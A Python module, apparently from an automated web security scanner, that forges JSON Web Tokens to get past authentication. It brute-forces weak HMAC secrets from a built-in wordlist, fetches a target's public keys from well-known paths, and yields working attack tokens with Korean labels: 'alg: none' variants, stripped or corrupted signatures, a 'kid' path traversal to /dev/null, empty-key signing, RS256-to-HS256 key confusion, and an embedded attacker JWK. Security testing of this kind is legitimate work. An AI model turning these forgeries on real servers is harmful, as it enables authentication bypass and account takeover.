"""Signed tokens (JWT): read them, and make ones that a careful server refuses."""

import base64
import hashlib
import hmac
import json
import random
import re
from functools import lru_cache

HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
KEY_FILES = ("/.well-known/jwks.json", "/jwks.json", "/jwks", "/api/jwks", "/oauth/jwks", "/encryptionkeys/jwt.pub",
             "/public.pem", "/public.key", "/jwt.pub", "/static/public.pem")
PEM = re.compile(r"-----BEGIN (?:RSA )?PUBLIC KEY-----.+?-----END (?:RSA )?PUBLIC KEY-----", re.DOTALL)
WEAK = ("secret", "secretkey", "secret_key", "random", "password", "changeme", "jwt", "jwt_secret",
        "jwtsecret", "key", "private", "test", "dev", "development", "admin", "123456", "your-secret-key",
        "your_secret_key", "your-256-bit-secret", "supersecret", "super-secret", "mysecret", "my-secret",
        "secret123", "default", "qwerty", "token", "flask", "django", "express", "example", "s3cr3t",
        "", "1234", "12345678", "keyboard cat", "shhhhh", "changethis", "change-me", "jwt-secret",
        *"""access auth login root user pass passw0rd letmein welcome master server app api node nodejs session hello world
        foo bar foobar abc123 1234567890 000000 topsecret my_secret mysecretkey my-secret-key my_secret_key thisisasecret
        this-is-a-secret privatekey private_key token_secret access_token_secret accesstoken refresh signature demo
        sample production prod staging local localhost database company spring laravel rails python java hmac hs256
        jwtkey jwt_key jwt-key jwtsecretkey jwt_secret_key secret1 secret1234 secretpassword verysecret very-secret
        notsecret nosecret 0123456789 qwerty123 iloveyou monkey dragon""".split())  # noqa: SIM905


def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def unb64(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def weak_key(token):
    head, body, sig = token.split(".")
    alg = json.loads(unb64(head)).get("alg", "")
    if alg not in HASHES:
        return None
    return next((w for w in WEAK if hmac.compare_digest(
        b64(hmac.new(w.encode(), f"{head}.{body}".encode(), HASHES[alg]).digest()), sig)), None)


# -- a key pair of our own: the attacking container has no crypto package


def _prime(bits):
    while True:
        n = random.getrandbits(bits) | (3 << bits - 2) | 1
        if any(n % p == 0 for p in (3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37)) or n % 65537 == 1:
            continue
        if all(pow(a, n - 1, n) == 1 for a in (2, 3, 5, 7)):
            return n


@lru_cache(maxsize=1)
def own_key():
    p, q = _prime(1024), _prime(1024)
    return p * q, pow(65537, -1, (p - 1) * (q - 1))


def rs256(data):
    n, d = own_key()
    digest = bytes.fromhex("3031300d060960864801650304020105000420") + hashlib.sha256(data).digest()
    block = b"\0\1" + b"\xff" * (256 - len(digest) - 3) + b"\0" + digest
    return pow(int.from_bytes(block, "big"), d, n).to_bytes(256, "big")


def _der(tag, content):
    size = len(content)
    long = size.to_bytes((size.bit_length() + 7) // 8, "big")
    return bytes([tag]) + (bytes([size]) if size < 128 else bytes([128 + len(long)]) + long) + content


def pem(n, e):
    """The two usual text forms of a public key."""
    ints = b"".join(_der(2, x.to_bytes(x.bit_length() // 8 + 1, "big")) for x in (n, e))
    raw = _der(48, ints)
    full = _der(48, bytes.fromhex("300d06092a864886f70d0101010500") + _der(3, b"\0" + raw))
    for name, der in (("PUBLIC KEY", full), ("RSA PUBLIC KEY", raw)):
        text = base64.b64encode(der).decode()
        lines = "\n".join(text[i:i + 64] for i in range(0, len(text), 64))
        yield f"-----BEGIN {name}-----\n{lines}\n-----END {name}-----"


def _from_jwk(k):
    if k.get("kty") == "RSA" and k.get("n") and k.get("e"):
        return list(pem(*(int.from_bytes(unb64(k[x]), "big") for x in ("n", "e"))))
    return []


def public_keys(scan, token):
    """Public keys the target shows to everyone, as text."""
    head = json.loads(unb64(token.split(".")[0]))
    if not str(head.get("alg", "")).startswith(("RS", "PS", "ES")):
        return []
    out = _from_jwk(head.get("jwk") or {})
    with scan.lock:
        if not hasattr(scan, "shown_keys"):
            scan.shown_keys = []
            for path in KEY_FILES:
                a = scan.client.send("GET", path)
                if a.ok:
                    scan.shown_keys += PEM.findall(a.text)
                    data = a.json()
                    for k in (data.get("keys") or [data]) if isinstance(data, dict) else []:
                        scan.shown_keys += _from_jwk(k) if isinstance(k, dict) else []
    return [*out, *scan.shown_keys][:6]


def forgeries(token, public=()):
    """(what, token) that a careful server refuses. Claims are the same: only the proof is missing."""
    head, body, sig = token.split(".")
    h = json.loads(unb64(head))

    def signed(header, key):
        first = b64(json.dumps(header).encode())
        return f"{first}.{body}.{b64(hmac.new(key, f'{first}.{body}'.encode(), hashlib.sha256).digest())}"

    for alg in ("none", "None", "NONE", "nOnE"):
        yield "서명 방식을 `none`으로 바꾼 토큰", f"{b64(json.dumps({**h, 'alg': alg}).encode())}.{body}."
    yield "서명을 지운 토큰", f"{head}.{body}."
    yield "서명을 망가뜨린 토큰", f"{head}.{body}.{b64(b'0' * 32)}"
    yield "서명 앞에 빈 글자를 넣은 토큰", f"{head}.{body}.%00{sig}"  # ends a string in some libraries
    yield "빈 파일을 서명 키로 가리킨 토큰", signed({**h, "alg": "HS256", "kid": "../../../../../../dev/null"}, b"")
    yield "빈 키로 서명한 토큰", signed({**h, "alg": "HS256"}, b"")
    for text in public:
        for key in (text, text + "\n"):
            yield "공개된 공개 키를 비밀 키처럼 써서 서명한 토큰", signed({**h, "alg": "HS256"}, key.encode())
    n, _ = own_key()
    jwk = {"kty": "RSA", "e": "AQAB", "n": b64(n.to_bytes(256, "big")), "kid": h.get("kid", "rp"),
           "alg": "RS256", "use": "sig"}
    first = b64(json.dumps({**h, "alg": "RS256", "jwk": jwk}).encode())
    yield "공격자의 공개 키를 토큰 안에 넣어 서명한 토큰", f"{first}.{body}.{b64(rs256(f'{first}.{body}'.encode()))}"
